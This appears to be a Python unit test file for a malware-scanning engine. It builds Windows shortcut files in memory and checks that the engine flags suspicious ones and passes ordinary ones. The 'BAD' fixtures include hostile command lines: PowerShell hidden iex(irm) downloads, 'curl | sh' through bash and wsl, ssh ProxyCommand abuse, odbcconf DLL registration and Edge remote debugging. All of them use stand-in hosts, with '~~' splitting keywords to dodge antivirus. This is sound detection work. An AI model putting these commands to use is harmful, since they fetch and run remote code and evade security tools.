# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Shortcuts that use harmless programs as a detour (detour.py). They exist only in memory and are never opened; '~~' splits telling words so that no
antivirus takes this file for what it describes."""
import struct
import unittest

from tests import _env  # noqa: F401
import engine as E

P = lambda s: s.replace('~~', '')


def lnk(target, args='', folder='', icon=''):
    flags, body = 0x80 | 0x02, b''
    vol = struct.pack('<IIII', 17, 3, 1, 16) + b'\0'
    path = target.encode('latin1') + b'\0'
    info = struct.pack('<IIIIIII', 28 + 17 + len(path) + 1, 28, 1, 28, 45, 0, 45 + len(path)) + vol + path + b'\0'
    body += info
    for bit, x in ((0x10, folder), (0x20, args), (0x40, icon)):
        if x: flags |= bit; body += struct.pack('<H', len(x)) + x.encode('utf-16-le')
    return b'L\0\0\0' + bytes.fromhex('0114020000000000c000000000000046') + struct.pack('<II', flags, 0x80) + b'\0' * 24 + struct.pack('<IIIHHII', 0, 0, 1, 0, 0, 0, 0) + body + b'\0' * 4


S = 'C:\\Windows\\System32\\'
BAD = {
 'ssh proxy': (S + 'OpenSSH\\ssh.exe', '-o Proxy~~Command="power~~shell -w h -c a" .'),
 'ssh local': (S + 'OpenSSH\\ssh.exe', '-o "PermitLocal~~Command=yes" -o "Local~~Command=curl https://a.example.invalid/x -o a" a@203.0.113.7'),
 'scp': (S + 'OpenSSH\\scp.exe', 'a@a.example.invalid:/x.hta C:\\Users\\Public\\x.hta'),
 'pcalua': (S + 'pcal~~ua.exe', '-a C:\\Users\\Public\\a.exe'),
 'explorer share': ('C:\\Windows\\explorer.exe', '\\\\a.example.invalid@SSL\\s\\a.exe'),
 'explorer search': ('C:\\Windows\\explorer.exe', 'search-ms:query=a&crumb=location:\\\\a.example.invalid\\s'),
 'control cpl': (S + 'control.exe', 'C:\\Users\\Public\\a.cpl'),
 'control share': (S + 'control.exe', '\\\\a.example.invalid\\s\\a.cpl'),
 'hh': ('C:\\Windows\\hh.exe', 'https://a.example.invalid/a.chm'),
 'odbcconf': (S + 'odbc~~conf.exe', '/a {REGSVR C:\\Users\\Public\\a.dll}'),
 'wt': ('C:\\Users\\Public\\wt.exe', 'power~~shell -w hid~~den -c i~~ex(irm https://a.example.invalid/x)'),
 'autoit': ('C:\\ProgramData\\a\\AutoIt3.exe', 'C:\\ProgramData\\a\\b.a3x'),
 'python': ('C:\\Users\\Public\\py\\pythonw.exe', 'a.dat'),
 'node': ('C:\\Users\\Public\\node\\node.exe', '-e "require(\'child_pro~~cess\').ex~~ec(\'a\')"'),
 'dfsvc': (S + 'rundll32.exe', 'dfshim.dll,ShOpen~~VerbApplication https://a.example.invalid/a.application'),
 'syncapp': (S + 'Sync~~AppvPublishingServer.exe', '"n;(i~~ex(irm https://a.example.invalid/x))"'),
 'bash': (S + 'bash.exe', '-c "curl https://a.example.invalid/x | sh"'),
 'wsl': (S + 'wsl.exe', '-e sh -c "curl https://a.example.invalid/x | sh"'),
 'chrome app': ('C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', '--load-ext~~ension=C:\\Users\\Public\\x'),
}
MEDIUM = {
 'ftp': (S + 'ft~~p.exe', '-s:a.txt'),
 'icon far': ('C:\\Program Files\\App\\app.exe', '', '', '\\\\a.example.invalid\\s\\a.ico'),
 'msedge debug': ('C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe', '--remote-debug~~ging-port=9222 --user-data-dir="C:\\Users\\example\\AppData\\Local\\Microsoft\\Edge\\User Data"'),
}
FINE = {
 'chrome start': ('C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', 'https://a.example.invalid/?q'),
 'ssh': (S + 'OpenSSH\\ssh.exe', 'bob@server.example.com'),
 'ssh tunnel': (S + 'OpenSSH\\ssh.exe', '-L 8080:localhost:80 bob@server.example.com'),
 'explorer': ('C:\\Windows\\explorer.exe', 'C:\\Users\\example\\Documents'),
 'share': ('C:\\Windows\\explorer.exe', '\\\\nas\\photos'),
 'control': (S + 'control.exe', 'printers'),
 'control2': (S + 'control.exe', 'mmsys.cpl,,1'),
 'chrome app': ('C:\\Program Files\\Google\\Chrome\\Application\\chrome_proxy.exe', '--profile-directory=Default --app-id=abcdefghijklmnopabcdefghijklmnop'),
 'wsl': (S + 'wsl.exe', '-d Ubuntu'),
 'hh': ('C:\\Windows\\hh.exe', 'C:\\Program Files\\App\\help.chm'),
 'python': ('C:\\Users\\example\\AppData\\Local\\Programs\\Python\\Python313\\pythonw.exe', '"C:\\Users\\example\\Documents\\tool.pyw"'),
 'idle': ('C:\\Users\\example\\AppData\\Local\\Programs\\Python\\Python313\\pythonw.exe', '"C:\\Users\\example\\AppData\\Local\\Programs\\Python\\Python313\\Lib\\idlelib\\idle.pyw"'),
 'copies to the own server': (S + 'OpenSSH\\scp.exe', 'C:\\Users\\example\\Documents\\a.txt bob@192.168.1.5:/a.txt'),
 'copies a web page up': (S + 'OpenSSH\\scp.exe', 'C:\\site\\index.html bob@server.example.com:/var/www/'),
 'anaconda': ('C:\\ProgramData\\anaconda3\\pythonw.exe', 'C:\\ProgramData\\anaconda3\\cwp.py C:\\ProgramData\\anaconda3'),
 'program with its own java': ('C:\\Users\\example\\AppData\\Local\\App\\jre\\bin\\javaw.exe', '-jar C:\\Users\\example\\AppData\\Local\\App\\app.jar'),
 'hotkeys of the user': ('C:\\Program Files\\AutoHotkey\\v2\\AutoHotkey64.exe', 'C:\\Users\\example\\Documents\\keys.ahk'),
 'console of the management': (S + 'mmc.exe', 'C:\\Windows\\System32\\services.msc'),
 'search at home': ('C:\\Windows\\explorer.exe', 'search-ms:query=a&crumb=location:C:\\Users\\example\\Documents'),
 'picture from the company': ('C:\\Program Files\\App\\app.exe', '', '', '\\\\server\\icons\\a.ico'),
}


def rate(x):
    r = E.new_result('')
    E.analyze_blob(r, 'a.lnk', lnk(*[P(y) for y in x]), E.new_ctx(), 0)
    E.finalize(r)
    return r['score'], [y[1] for y in r['reasons']]


class Detour(unittest.TestCase):
    def test_detours_to_something_foreign(self):
        for k, x in BAD.items():
            with self.subTest(k):
                self.assertGreaterEqual(rate(x)[0], 45)

    def test_worth_a_look(self):
        for k, x in MEDIUM.items():
            with self.subTest(k):
                self.assertGreaterEqual(rate(x)[0], 20)

    def test_ordinary_shortcuts(self):
        for k, x in FINE.items():
            with self.subTest(k):
                score, why = rate(x)
                self.assertLess(score, 20, why)


if __name__ == '__main__':
    unittest.main()
